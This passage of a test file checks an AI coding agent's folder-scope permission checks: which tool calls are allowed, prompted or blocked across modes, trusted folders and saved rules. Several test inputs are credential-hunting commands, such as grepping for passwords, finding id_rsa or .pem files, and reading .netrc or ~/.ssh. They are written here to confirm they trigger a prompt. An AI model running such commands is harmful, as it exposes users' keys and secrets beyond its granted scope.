      expect((await decide('Read', { file_path: skillFile }, 'safe')).type).toBe('allow');
    } finally {
      setBuiltinSkillsDirForTests(undefined);
      rmSync(skills, { recursive: true, force: true });
    }
  });

  it('asks in every mode that can ask, including Execute; Explore blocks', async () => {
    for (const mode of ['ask', 'guarded', 'allow-all'] as const) {
      const write = await decide('Write', { file_path: join(systemOutside, 'a.txt'), content: 'x' }, mode);
      expect({ mode, type: write.type }).toEqual({ mode, type: 'prompt' });
      if (write.type === 'prompt') expect(write.description).toStartWith('Writes outside the connected folders');
      const read = await decide('Read', { file_path: join(homeOutside, 'notes.txt') }, mode);
      expect({ mode, type: read.type }).toEqual({ mode, type: 'prompt' });
    }
    // Plan asks too (as Claude Code's plan mode does), and refuses only where nobody can answer
    expect((await decide('Read', { file_path: join(homeOutside, 'notes.txt') }, 'safe')).type).toBe('prompt');
    expect(runPreToolUseChecks({ ...input('Read', { file_path: join(homeOutside, 'notes.txt') }, 'safe'), canAsk: () => false }).type).toBe('block');
    // Inside the project nothing changes in Execute
    expect((await decide('Write', { file_path: join(project, 'a.ts'), content: 'x' }, 'allow-all')).type).toBe('allow');
    expect((await decide('Read', { file_path: join(project, 'a.ts') }, 'allow-all')).type).toBe('allow');
  });

  it('the user widens the scope: Always Allow for the folder, trusting it, allowedWritePaths or an allow rule', async () => {
    const manager = new PermissionManager({ workspaceId: 'ws', sessionId: SESSION, workingDirectory: project });
    const first = await decide('Write', { file_path: join(systemOutside, 'a.txt'), content: 'x' }, 'allow-all', manager);
    if (first.type !== 'prompt' || !first.remember) throw new Error('expected a rememberable prompt');
    manager.remember(first.remember);
    expect((await decide('Write', { file_path: join(systemOutside, 'b.txt'), content: 'x' }, 'allow-all', manager)).type).toBe('allow');

    // Ask mode: one prompt for both checks, and "Always Allow" covers both
    const askManager = new PermissionManager({ workspaceId: 'ws', sessionId: SESSION, workingDirectory: project });
    const ask = await decide('Write', { file_path: join(systemOutside, 'c.txt'), content: 'x' }, 'ask', askManager);
    if (ask.type !== 'prompt' || !ask.remember) throw new Error('expected a rememberable prompt');
    askManager.remember(ask.remember);
    expect((await decide('Write', { file_path: join(systemOutside, 'd.txt'), content: 'x' }, 'ask', askManager)).type).toBe('allow');

    addTrustedFolder(homeOutside);
    expect((await decide('Read', { file_path: join(homeOutside, 'notes.txt') }, 'allow-all')).type).toBe('allow');
    removeTrustedFolder(homeOutside);

    // The glob names the folder as the user would on this system (with its drive on Windows)
    writeFileSync(join(workspaceRootPath, 'permissions.json'), JSON.stringify({ allowedWritePaths: [`${resolve(systemOutside)}/**`] }));
    permissionsConfigCache.clear();
    expect((await decide('Write', { file_path: join(systemOutside, 'e.txt'), content: 'x' }, 'allow-all')).type).toBe('allow');

    writeFileSync(join(workspaceRootPath, 'permissions.json'), JSON.stringify({ rules: [{ capability: 'tool', match: 'Read', effect: 'allow' }] }));
    permissionsConfigCache.clear();
    expect((await decide('Read', { file_path: join(homeOutside, 'notes.txt') }, 'allow-all')).type).toBe('allow');
  });

  // Found in the app: after "don't ask again for: touch *" the agent could write any file of the computer in Manual
  it('a saved command rule covers the connected folders, and others only where it names them', async () => {
    const outside = shellWord(systemOutside);
    const rule = (match: string) => {
      writeFileSync(join(workspaceRootPath, 'permissions.json'), JSON.stringify({ rules: [{ capability: 'shell', match, effect: 'allow' }] }));
      permissionsConfigCache.clear();
    };
    rule('touch *');
    for (const mode of ['ask', 'accept-edits', 'guarded', 'allow-all'] as const) {
      expect({ mode, type: (await decide('Bash', { command: 'touch a.txt' }, mode)).type }).toEqual({ mode, type: 'allow' });
      const there = await decide('Bash', { command: `touch "${outside}/a.txt"` }, mode);
      expect({ mode, type: there.type }).toEqual({ mode, type: 'prompt' });
      if (there.type === 'prompt') expect(there.description).toStartWith('Writes outside the connected folders');
    }
    rule(`touch ${outside}/*`);
    expect((await decide('Bash', { command: `touch ${outside}/a.txt` }, 'ask')).type).toBe('allow');
  });

  it('a saved command rule does not run commands in a folder that is not trusted', async () => {
    writeFileSync(join(workspaceRootPath, 'permissions.json'), JSON.stringify({ rules: [{ capability: 'shell', match: 'npm test *', effect: 'allow' }] }));
    permissionsConfigCache.clear();
    expect((await decide('Bash', { command: 'npm test' }, 'ask')).type).toBe('allow');
    removeTrustedFolder(project);
    for (const mode of ['ask', 'accept-edits', 'guarded', 'allow-all'] as const) {
      const asked = await decide('Bash', { command: 'npm test' }, mode);
      expect({ mode, type: asked.type }).toEqual({ mode, type: 'prompt' });
      if (asked.type === 'prompt') expect(asked.description).toStartWith('Untrusted folder');
    }
  });
});

describe('multi-root sessions (E2-10)', () => {
  /** A second folder of the session, in home (where reads are confined too) */
  let extra: string;
  beforeEach(() => {
    addTrustedFolder(project);
    extra = mkdtempSync(join(homedir(), 'second-'));
  });
  // In the real home folder on Windows, like the project
  afterEach(() => rmSync(extra, { recursive: true, force: true }));

  async function decideWith(toolName: string, toolInput: Record<string, unknown>, mode: PermissionMode, additionalDirectories?: string[]) {
    const ctx = { ...input(toolName, toolInput, mode), additionalDirectories };
    return applyGuardedModeCheck(runPreToolUseChecks(ctx), ctx, null);
  }

  it('connects the extra folders like the working directory', () => {
    const ctx = { workingDirectory: project, additionalDirectories: [extra], workspaceRootPath };
    expect(getFolderScopeViolation('Read', { file_path: join(extra, 'a.ts') }, ctx)).toBeNull();
    expect(getFolderScopeViolation('Write', { file_path: join(extra, 'src', 'a.ts') }, ctx)).toBeNull();
    expect(getFolderScopeViolation('Grep', { pattern: 'x', path: extra }, ctx)).toBeNull();
    expect(getFolderScopeViolation('Bash', { command: `echo hi > ${shellWord(extra)}/out.txt` }, ctx)).toBeNull();
    // Without it, the same folder is outside
    const single = { workingDirectory: project, workspaceRootPath };
    expect(getFolderScopeViolation('Read', { file_path: join(extra, 'a.ts') }, single)).toMatchObject({ access: 'read' });
    // A sibling whose name starts the same is not inside it
    expect(getFolderScopeViolation('Read', { file_path: `${extra}-other/a.ts` }, ctx)).toMatchObject({ access: 'read' });
  });

  it('lets the agent read and edit files in the extra folders without asking, in every mode', async () => {
    for (const mode of ['ask', 'guarded', 'allow-all'] as const) {
      expect({ mode, type: (await decideWith('Read', { file_path: join(extra, 'notes.txt') }, mode, [extra])).type }).toEqual({ mode, type: 'allow' });
    }
    expect((await decideWith('Read', { file_path: join(extra, 'notes.txt') }, 'safe', [extra])).type).toBe('allow');
    expect((await decideWith('Edit', { file_path: join(extra, 'a.ts'), old_string: 'a', new_string: 'b' }, 'allow-all', [extra])).type).toBe('allow');
    // Guarded mode: a write in an extra folder is inside the project, one elsewhere is not
    expect((await decideWith('Write', { file_path: join(extra, 'a.ts'), content: 'x' }, 'guarded', [extra])).type).toBe('allow');
    expect((await decideWith('Write', { file_path: join(systemOutside, 'a.ts'), content: 'x' }, 'guarded', [extra])).type).toBe('prompt');
    // Not a session folder: confined as before
    expect((await decideWith('Read', { file_path: join(extra, 'notes.txt') }, 'allow-all')).type).toBe('prompt');
    expect((await decideWith('Read', { file_path: join(extra, 'notes.txt') }, 'safe')).type).toBe('prompt');
  });
});

describe('a read that goes down into the home folder from above it (#1806)', () => {
  const read = (tool: string, toolInput: Record<string, unknown>) => {
    const violation = getFolderScopeViolation(tool, toolInput, { workingDirectory: project, workspaceRootPath });
    return violation && { access: violation.access, paths: violation.paths };
  };
  const bash = (command: string) => read('Bash', { command });
  /** The folder that holds the home folder, as `/home` holds `/home/anna`. */
  let above: string;
  beforeEach(() => { above = shellWord(dirname(homedir())); });

  it('asks for a search of the whole disk, or of the folder of all homes, in every mode that can ask', async () => {
    const root = parse(homedir()).root;
    expect(bash('grep -rl "class OrderCancelWindow" / 2>/dev/null | grep -v "^/proc" | head -20')).toEqual({ access: 'read', paths: [root] });
    for (const command of [`grep -rn password ${above}`, `find ${above} -name id_rsa`, `rg token ${above}`, `fd id_rsa ${above}`, `ls -laR ${above}`, `tree ${above}`,
      `cd ${above} && rg token`, `cd ${above} && find . -name id_rsa`, `cp -r ${above} ./copy`, `find ${above} -maxdepth 3 -name '*.pem'`]) {
      expect({ command, asks: bash(command)?.access }).toEqual({ command, asks: 'read' });
    }
    expect(read('Grep', { pattern: 'token', path: above })?.access).toBe('read');
    expect(read('Find', { pattern: '*.pem', path: above })?.access).toBe('read');
    addTrustedFolder(project);
    for (const mode of ['safe', 'ask', 'accept-edits', 'guarded', 'allow-all'] as const) {
      expect({ mode, type: (await decide('Bash', { command: `grep -rn password ${above}` }, mode)).type }).toEqual({ mode, type: 'prompt' });
    }
  });

  it('asks for each way to write the home folder', () => {
    const name = homedir().split(/[\\/]/).at(-1)!;
    for (const command of ['cat ${HOME}/.netrc', 'cat "${HOME}/.netrc"', 'ls $HOME', 'ls -R ${HOME}', `cat ${above}/*/.netrc`, `cat ${above}/${name.slice(0, -1)}?/.netrc`,
      `cat ${above}/{${name},ben}/.netrc`, 'D=~/Downloads; ls "$D"', `D=${above}; cat $D/${name}/.netrc`, `cd ${above} && ls ${name}`]) {
      expect({ command, asks: bash(command)?.access }).toEqual({ command, asks: 'read' });
    }
    expect(read('Glob', { pattern: '~/.ssh/*' })).toEqual({ access: 'read', paths: [join(homedir(), '.ssh')] });
    expect(read('Glob', { pattern: '**/id_rsa', path: above })?.access).toBe('read');
  });

  it('asks nothing where the read stops above the home folder, or goes elsewhere', () => {
    for (const command of ['ls /', `ls -la ${above}`, 'find / -maxdepth 1', `find ${above} -maxdepth 1 -type d`, 'cat /etc/hosts', 'grep -r localhost /etc /usr/share',
      'find /usr -name javac', 'grep -rn "/" src', 'grep -rn "/home" .', 'rg password', 'find . -name "*.cs"', 'D=src; grep -r x $D', 'cat src/[id]/page.tsx', 'cp -r src dist']) {
      expect({ command, asks: bash(command) }).toEqual({ command, asks: null });
    }
    expect(read('Ls', { path: '/' })).toBeNull();
    expect(read('Glob', { pattern: '**/*.cs' })).toBeNull();
    expect(read('Glob', { pattern: '/etc/*.conf' })).toBeNull();
  });
});

describe('folder roots (found in the app: `df -h /c` asked "Reads outside the connected folders (C:\\)")', () => {
  it('keep their separator: C:\\ is the drive root, not the current folder on drive C', () => {
    const root = parse(homedir()).root; // C:\ on Windows, / elsewhere
    expect(normalizeFolderPath(root)).toBe(root);
    expect(isPathInside(normalizeFolderPath(homedir()), normalizeFolderPath(root))).toBe(false);
    expect(isPathInside(normalizeFolderPath(root), normalizeFolderPath(homedir()))).toBe(true);
  });
});

describe('switches of MSBuild that start with a slash (a cloud run asked before each build of a .NET service)', () => {
  const ctx = { workingDirectory: '/data/worktrees/shop', workspaceRootPath: '/data/workspaces/w' };
  const paths = (command: string) => getFolderScopeViolation('Bash', { command }, ctx)?.paths ?? null;

  it.skipIf(process.platform === 'win32')('are no folders', () => {
    for (const command of [
      'dotnet test tests/Service.Tests/Service.Tests.csproj -m:1 /p:UseSharedCompilation=false --nologo',
      'dotnet build /m /nologo /warnaserror',
      'dotnet msbuild Shop.proj /t:Build /v:m',
      'msbuild Shop.sln "/t:Clean;Build" /p:Configuration=Release /clp:ErrorsOnly',
      'vstest.console Shop.Tests.dll /logger:trx /TestCaseFilter:Name~Cart',
      'dotnet build src/Shop.csproj /bl:logs/build.binlog',
    ]) expect({ command, paths: paths(command) }).toEqual({ command, paths: null });
  });

  it.skipIf(process.platform === 'win32')('name a file outside the folders only in their value', () => {
    expect(paths('dotnet build /p:OutDir=/srv/out')).toEqual(['/srv/out']);
    expect(paths('dotnet build /bl:/srv/build.binlog')).toEqual(['/srv/build.binlog']);
    expect(paths('msbuild Shop.sln /p:OutDir=../../elsewhere/')).toEqual(['/data/elsewhere']);
    // what is no switch is still a path, and so is the same word for another program
    expect(paths('dotnet new console -o /srv')).toEqual(['/srv']);
    expect(paths('dotnet build /srv/shop/Shop.csproj')).toEqual(['/srv/shop/Shop.csproj']);
    expect(paths('dotnet build && rm /p:x')).toEqual(['/p:x']);
  });
});

describe('the class path of a Java program is several paths, and all of them are only read (#1111)', () => {
  const ctx = { workingDirectory: '/data/worktrees/shop', workspaceRootPath: '/data/workspaces/w' };
  const paths = (command: string) => getFolderScopeViolation('Bash', { command }, ctx)?.paths ?? null;
  const writes = (command: string) => shellPaths(command, '/data/worktrees/shop', 'linux').filter(p => p.access === 'write').map(p => p.path);

  it.skipIf(process.platform === 'win32')('starting a program of its own asks nobody', () => {
    for (const command of [
      'CP=$(cat /tmp/cp.txt)\n/opt/jdk/bin/javac -cp "$CP" -d /tmp /tmp/Print.java && /opt/jdk/bin/java -cp "/tmp:$CP" Print 2>&1 | tail -30',
      'java -classpath build/classes:/data/home/.gradle/caches/a.jar com.acme.Main',
      'java -jar /data/home/.m2/repository/tool.jar --help',
      'javap -cp /data/home/.gradle/caches/a.jar -p com.acme.Main',
      'unzip -l /data/home/.gradle/caches/a.jar | grep acme',
      'unzip -p /data/home/.gradle/caches/a.jar META-INF/MANIFEST.MF',
      'jar tf /data/home/.gradle/caches/a.jar',
      'tar -tzf /srv/backup.tgz',
    ]) expect({ command, writes: writes(command).filter(path => !path.startsWith('/tmp')) }).toEqual({ command, writes: [] });
    expect(paths('java -cp "/tmp:$CP" Print')).toBe(null);
  });

  it('each part of the class path is looked at as a file that is read', () => {
    expect(shellPaths('java -cp /srv/a.jar:lib/b.jar:/tmp Main', '/data/worktrees/shop', 'linux')).toEqual([
      { path: '/srv/a.jar', access: 'read' }, { path: '/data/worktrees/shop/lib/b.jar', access: 'read' }, { path: '/tmp', access: 'read' }]);
    expect(shellPaths('java -cp "C:/libs/a.jar;D:/b.jar" Main', 'C:\\work', 'win32')).toEqual([
      { path: 'C:\\libs\\a.jar', access: 'read' }, { path: 'D:\\b.jar', access: 'read' }]);
  });

  it('what does write is still a write', () => {
    expect(writes('javac -cp /srv/a.jar -d /srv/classes A.java')).toEqual(['/srv/classes']);
    expect(writes('java -jar tool.jar /srv/out.txt')).toEqual(['/srv/out.txt']);
    expect(writes('rm -cp /srv/a:/srv/b')).toEqual(['/srv/a:/srv/b']);
    expect(writes('unzip -o a.zip -d /srv')).toEqual(['/srv']);
    expect(writes('unzip -l a.zip -d /srv')).toEqual(['/srv']);
    expect(writes('unzip -T /srv/a.zip')).toEqual(['/srv/a.zip']);
    expect(writes('jar cf /srv/a.jar .')).toEqual(['/srv/a.jar']);
    expect(writes('tar -xtf /srv/a.tar')).toEqual(['/srv/a.tar']);
    expect(writes('tar czf /srv/a.tgz .')).toEqual(['/srv/a.tgz']);
  });
});
